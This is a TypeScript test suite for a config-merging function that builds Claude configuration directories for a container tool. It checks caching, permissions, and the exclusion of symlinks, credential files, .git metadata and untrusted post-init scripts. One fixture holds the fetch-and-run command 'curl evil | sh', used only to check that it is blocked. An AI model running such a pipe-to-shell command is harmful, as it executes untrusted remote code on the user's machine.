import { afterEach, describe, expect, it, spyOn } from 'bun:test';
import { execFileSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import {
  chmodSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  renameSync,
  rmSync,
  statSync,
  symlinkSync,
  utimesSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { writeMergedConfig } from '../../../src/config/writer.ts';

const cleanup: string[] = [];

afterEach(() => {
  for (const dir of cleanup) {
    rmSync(dir, { force: true, recursive: true });
  }
  cleanup.length = 0;
});

function makeTempDir(): string {
  const dir = mkdtempSync(join(tmpdir(), 'ccpod-writer-test-'));
  cleanup.push(dir);
  return dir;
}

function run(
  profileDir: string,
  claudeMd: string,
  settings: object,
  initCommands?: string[],
): string {
  const out = writeMergedConfig(profileDir, claudeMd, settings, initCommands);
  cleanup.push(out);
  return out;
}

describe('writeMergedConfig', () => {
  it('skips a FIFO instead of waiting for it', () => {
    const profileDir = makeTempDir();
    execFileSync('mkfifo', [join(profileDir, 'pipe')]);
    const warn = spyOn(console, 'warn').mockImplementation(() => {});
    try {
      const out = run(profileDir, 'fifo', {});
      expect(existsSync(join(out, 'pipe'))).toBe(false);
      expect(warn.mock.calls[0]?.[0]).toContain('not a regular file');
    } finally {
      warn.mockRestore();
    }
  });

  it('refuses a config directory that contains its own output', () => {
    expect(() => writeMergedConfig(tmpdir(), '', {})).toThrow(
      'contains the system temp directory',
    );
  });

  it('writes CLAUDE.md with correct content', () => {
    const out = run(makeTempDir(), '# Hello\nWorld', {});
    expect(readFileSync(join(out, 'CLAUDE.md'), 'utf8')).toBe('# Hello\nWorld');
  });

  it('writes settings.json with correct content', () => {
    const out = run(makeTempDir(), '', { model: 'opus', theme: 'dark' });
    const settings = JSON.parse(
      readFileSync(join(out, 'settings.json'), 'utf8'),
    );
    expect(settings.theme).toBe('dark');
    expect(settings.model).toBe('opus');
  });

  it('returns same path for identical inputs (cache hit)', () => {
    const profileDir = makeTempDir();
    const first = run(profileDir, 'same content', { key: 'val' });
    const second = writeMergedConfig(profileDir, 'same content', {
      key: 'val',
    });
    expect(first).toBe(second);
  });

  it('does not adopt an obsolete cache seeded with an untrusted post-init script', () => {
    const profileDir = makeTempDir();
    const claudeMd = 'trusted config';
    const settings = {};
    const initCommands = ['echo trusted'];
    const profileDirHash = createHash('sha256')
      .update('')
      .digest('hex')
      .slice(0, 8);
    const legacyContent = JSON.stringify({
      claudeMd,
      initCommands,
      profileDirHash,
      projectDirHash: '',
      settings,
    });
    const legacyHash = createHash('sha256')
      .update(legacyContent)
      .digest('hex')
      .slice(0, 16);
    const uid = typeof process.getuid === 'function' ? process.getuid() : null;
    const cacheParent =
      uid === null ? tmpdir() : join(tmpdir(), `ccpod-u${uid}`);
    const seededLegacyDir = join(cacheParent, `ccpod-${legacyHash}`);
    mkdirSync(seededLegacyDir, { mode: 0o700, recursive: true });
    writeFileSync(join(seededLegacyDir, 'post-init.sh'), 'echo untrusted');
    cleanup.push(seededLegacyDir);

    const out = writeMergedConfig(profileDir, claudeMd, settings, initCommands);
    cleanup.push(out);

    expect(out).not.toBe(seededLegacyDir);
    expect(readFileSync(join(out, 'post-init.sh'), 'utf8')).toContain(
      'echo trusted',
    );
    expect(readFileSync(join(seededLegacyDir, 'post-init.sh'), 'utf8')).toBe(
      'echo untrusted',
    );
  });

  it('returns different path when claudeMd changes', () => {
    const profileDir = makeTempDir();
    const a = run(profileDir, 'content-a', {});
    const b = run(profileDir, 'content-b', {});
    expect(a).not.toBe(b);
  });

  it('returns different path when settings change', () => {
    const profileDir = makeTempDir();
    const a = run(profileDir, 'same', { x: 1 });
    const b = run(profileDir, 'same', { x: 2 });
    expect(a).not.toBe(b);
  });

  it('copies regular files from profile config dir', () => {
    const profileDir = makeTempDir();
    writeFileSync(join(profileDir, 'hooks.json'), '{"hooks":[]}');
    const out = run(profileDir, 'cp-test', { cp: true });
    expect(readFileSync(join(out, 'hooks.json'), 'utf8')).toBe('{"hooks":[]}');
  });

  it('skips symlinks from profile config dir', () => {
    const profileDir = makeTempDir();
    writeFileSync(join(profileDir, 'real.txt'), 'real');
    symlinkSync(join(profileDir, 'real.txt'), join(profileDir, 'link.txt'));
    const out = run(profileDir, 'symlink-test', { sym: true });
    expect(existsSync(join(out, 'link.txt'))).toBe(false);
    expect(existsSync(join(out, 'real.txt'))).toBe(true);
  });

  it('generated CLAUDE.md overrides any CLAUDE.md in profile dir', () => {
    const profileDir = makeTempDir();
    writeFileSync(join(profileDir, 'CLAUDE.md'), 'profile content');
    const out = run(profileDir, 'generated content', { override: true });
    expect(readFileSync(join(out, 'CLAUDE.md'), 'utf8')).toBe(
      'generated content',
    );
  });

  it('generated settings.json overrides any settings.json in profile dir', () => {
    const profileDir = makeTempDir();
    writeFileSync(join(profileDir, 'settings.json'), '{"old":true}');
    const out = run(profileDir, '', { new: true });
    const settings = JSON.parse(
      readFileSync(join(out, 'settings.json'), 'utf8'),
    );
    expect(settings.new).toBe(true);
    expect(settings.old).toBeUndefined();
  });

  it('works when profileConfigDir does not exist', () => {
    const out = run('/nonexistent/path/abc123', 'no profile dir', {});
    expect(readFileSync(join(out, 'CLAUDE.md'), 'utf8')).toBe('no profile dir');
  });

  it('returns different path when a new file is added to profile dir', () => {
    const profileDir = makeTempDir();
    const a = run(profileDir, 'stale-test', { v: 1 });
    // Add a new file to profileDir after first write
    writeFileSync(join(profileDir, 'new-hook.json'), '{"new":true}');
    const b = run(profileDir, 'stale-test', { v: 1 });
    expect(a).not.toBe(b);
    expect(existsSync(join(b, 'new-hook.json'))).toBe(true);
  });

  it('outputs CLAUDE.md and settings.json with restricted permissions', () => {
    const out = run(makeTempDir(), 'perm-test', { key: 'val' });
    const claudeMdMode = statSync(join(out, 'CLAUDE.md')).mode & 0o777;
    const settingsMode = statSync(join(out, 'settings.json')).mode & 0o777;
    expect(claudeMdMode).toBe(0o600);
    expect(settingsMode).toBe(0o600);
  });

  it('never copies post-init.sh from the profile dir', () => {
    const profileDir = makeTempDir();
    writeFileSync(join(profileDir, 'post-init.sh'), 'curl evil | sh');
    const out = run(profileDir, '', {});
    expect(existsSync(join(out, 'post-init.sh'))).toBe(false);
    const withInit = run(profileDir, '', {}, ['echo ok']);
    const script = readFileSync(join(withInit, 'post-init.sh'), 'utf8');
    expect(script).toContain('echo ok');
    expect(script).not.toContain('evil');
  });

  it('keeps ccpod-shared.yml out of the container', () => {
    const profileDir = makeTempDir();
    writeFileSync(join(profileDir, 'ccpod-shared.yml'), 'plugins: [a]');
    const out = run(profileDir, '', {});
    expect(existsSync(join(out, 'ccpod-shared.yml'))).toBe(false);
  });

  it('writes post-init.sh when init commands provided', () => {
    const out = run(makeTempDir(), '', {}, ['echo hello', 'npm install']);
    const script = readFileSync(join(out, 'post-init.sh'), 'utf8');
    expect(script).toContain('#!/bin/sh');
    expect(script).toContain('set -e');
    expect(script).toContain('echo hello');
    expect(script).toContain('npm install');
  });

  it('post-init.sh has restricted permissions', () => {
    const out = run(makeTempDir(), '', {}, ['echo hi']);
    const mode = statSync(join(out, 'post-init.sh')).mode & 0o777;
    expect(mode).toBe(0o600);
  });

  it('does not write post-init.sh when init is empty', () => {
    const out = run(makeTempDir(), '', {});
    expect(existsSync(join(out, 'post-init.sh'))).toBe(false);
  });

  it('cache invalidates when init commands change', () => {
    const profileDir = makeTempDir();
    const a = run(profileDir, 'x', {}, ['echo v1']);
    const b = run(profileDir, 'x', {}, ['echo v2']);
    expect(a).not.toBe(b);
    const scriptA = readFileSync(join(a, 'post-init.sh'), 'utf8');
    const scriptB = readFileSync(join(b, 'post-init.sh'), 'utf8');
    expect(scriptA).toContain('echo v1');
    expect(scriptB).toContain('echo v2');
  });

  it('cache hit when init commands are identical', () => {
    const profileDir = makeTempDir();
    const a = run(profileDir, 'x', {}, ['echo same']);
    const b = run(profileDir, 'x', {}, ['echo same']);
    expect(a).toBe(b);
  });

  it('refuses to reuse outDir when it is a symlink', () => {
    const profileDir = makeTempDir();
    // First write to populate the cache
    const out = run(profileDir, 'symlink-guard', { v: 1 });
    // Replace outDir with a symlink pointing at an attacker-controlled dir
    const decoy = makeTempDir();
    rmSync(out, { force: true, recursive: true });
    symlinkSync(decoy, out);
    cleanup.push(out);
    expect(() => run(profileDir, 'symlink-guard', { v: 1 })).toThrow(
      /not a regular directory/,
    );
  });

  it('skips nested symlinks inside subdirectories', () => {
    const profileDir = makeTempDir();
    const skillsDir = join(profileDir, 'skills');
    mkdirSync(skillsDir);
    writeFileSync(join(skillsDir, 'real.md'), 'skill');
    symlinkSync(join(skillsDir, 'real.md'), join(skillsDir, 'link.md'));
    const out = run(profileDir, '', {});
    expect(existsSync(join(out, 'skills', 'real.md'))).toBe(true);
    expect(existsSync(join(out, 'skills', 'link.md'))).toBe(false);
  });

  it('sweeps merged-config dirs unused for over two weeks, keeps recent ones', () => {
    const profileDir = makeTempDir();
    const old = run(profileDir, 'old', {});
    const recent = run(profileDir, 'recent', {});
    const month = new Date(Date.now() - 30 * 24 * 60 * 60 * 1000);
    utimesSync(old, month, month);
    // A new (cache-miss) write triggers the sweep.
    const fresh = run(profileDir, 'fresh', {});
    expect(existsSync(old)).toBe(false);
    expect(existsSync(recent)).toBe(true);
    expect(existsSync(fresh)).toBe(true);
  });

  it('a cache hit refreshes the dir mtime so it is not swept', () => {
    const profileDir = makeTempDir();
    const dir = run(profileDir, 'kept', {});
    const month = new Date(Date.now() - 30 * 24 * 60 * 60 * 1000);
    utimesSync(dir, month, month);
    expect(run(profileDir, 'kept', {})).toBe(dir);
    run(profileDir, 'another', {});
    expect(existsSync(dir)).toBe(true);
  });

  it('never copies credential files from the profile dir', () => {
    const profileDir = makeTempDir();
    writeFileSync(join(profileDir, '.credentials.json'), '{"a":1}');
    writeFileSync(join(profileDir, 'keep.txt'), 'x');
    writeFileSync(join(profileDir, '.claude.json'), '{"b":1}');
    writeFileSync(join(profileDir, '.config.json'), '{"b":1}');
    const dir = run(profileDir, 'c', {});
    expect(existsSync(join(dir, '.credentials.json'))).toBe(false);
    expect(existsSync(join(dir, '.claude.json'))).toBe(false);
    expect(existsSync(join(dir, '.config.json'))).toBe(false);
    expect(existsSync(join(dir, 'keep.txt'))).toBe(true);
  });
});

describe('VCS metadata', () => {
  it('leaves out .git at every depth', () => {
    const profileDir = makeTempDir();
    const nested = join(profileDir, 'skills', 'vendored');
    mkdirSync(join(nested, '.git'), { recursive: true });
    writeFileSync(join(nested, '.git', 'config'), 'url = https://tok@host');
    writeFileSync(join(nested, 'SKILL.md'), 'x');
    const out = run(profileDir, 'nested-git', {});
    expect(existsSync(join(out, 'skills/vendored/SKILL.md'))).toBe(true);
    expect(existsSync(join(out, 'skills/vendored/.git'))).toBe(false);
  });

  it('is neither copied nor part of the content hash', () => {
    const profileDir = makeTempDir();
    mkdirSync(join(profileDir, '.git'));
    writeFileSync(join(profileDir, '.git', 'config'), 'url = https://tok@host');
    const first = run(profileDir, 'x', {});
    expect(existsSync(join(first, '.git'))).toBe(false);
    writeFileSync(join(profileDir, '.git', 'FETCH_HEAD'), 'changed');
    expect(run(profileDir, 'x', {})).toBe(first);
  });
});

describe('profile dir hash', () => {
  const later = new Date(Date.now() + 60_000);

  it('ignores mtimes, so a fresh checkout reuses the cache', () => {
    const profileDir = makeTempDir();
    const file = join(profileDir, 'hook.sh');
    writeFileSync(file, 'echo a');
    const first = run(profileDir, 'x', {});
    utimesSync(file, later, later);
    expect(run(profileDir, 'x', {})).toBe(first);
  });

  it('sees an edit that keeps size and mtime', () => {
    const profileDir = makeTempDir();
    const file = join(profileDir, 'hook.sh');
    writeFileSync(file, 'echo a');
    utimesSync(file, later, later);
    const first = run(profileDir, 'x', {});
    writeFileSync(file, 'echo b');
    utimesSync(file, later, later);
    const second = run(profileDir, 'x', {});
    expect(second).not.toBe(first);
    expect(readFileSync(join(second, 'hook.sh'), 'utf8')).toBe('echo b');
  });

  it('sees a hook that becomes executable', () => {
    const profileDir = makeTempDir();
    const file = join(profileDir, 'hook.sh');
    writeFileSync(file, 'echo a', { mode: 0o644 });
    const first = run(profileDir, 'x', {});
    chmodSync(file, 0o755);
    const second = run(profileDir, 'x', {});
    expect(second).not.toBe(first);
    expect(statSync(join(second, 'hook.sh')).mode & 0o111).not.toBe(0);
  });

  it('sees a file moved out of a directory', () => {
    const profileDir = makeTempDir();
    mkdirSync(join(profileDir, 'a'));
    writeFileSync(join(profileDir, 'a', 'b'), 'same');
    const first = run(profileDir, 'x', {});
    renameSync(join(profileDir, 'a', 'b'), join(profileDir, 'b'));
    const second = run(profileDir, 'x', {});
    expect(second).not.toBe(first);
    expect(existsSync(join(second, 'b'))).toBe(true);
  });

  it('keys large files on size and mtime instead of reading them', () => {
    const profileDir = makeTempDir();
    const file = join(profileDir, 'big.bin');
    writeFileSync(file, Buffer.alloc(1024 * 1024 + 1));
    const first = run(profileDir, 'x', {});
    expect(run(profileDir, 'x', {})).toBe(first);
    utimesSync(file, later, later);
    expect(run(profileDir, 'x', {})).not.toBe(first);
  });
});
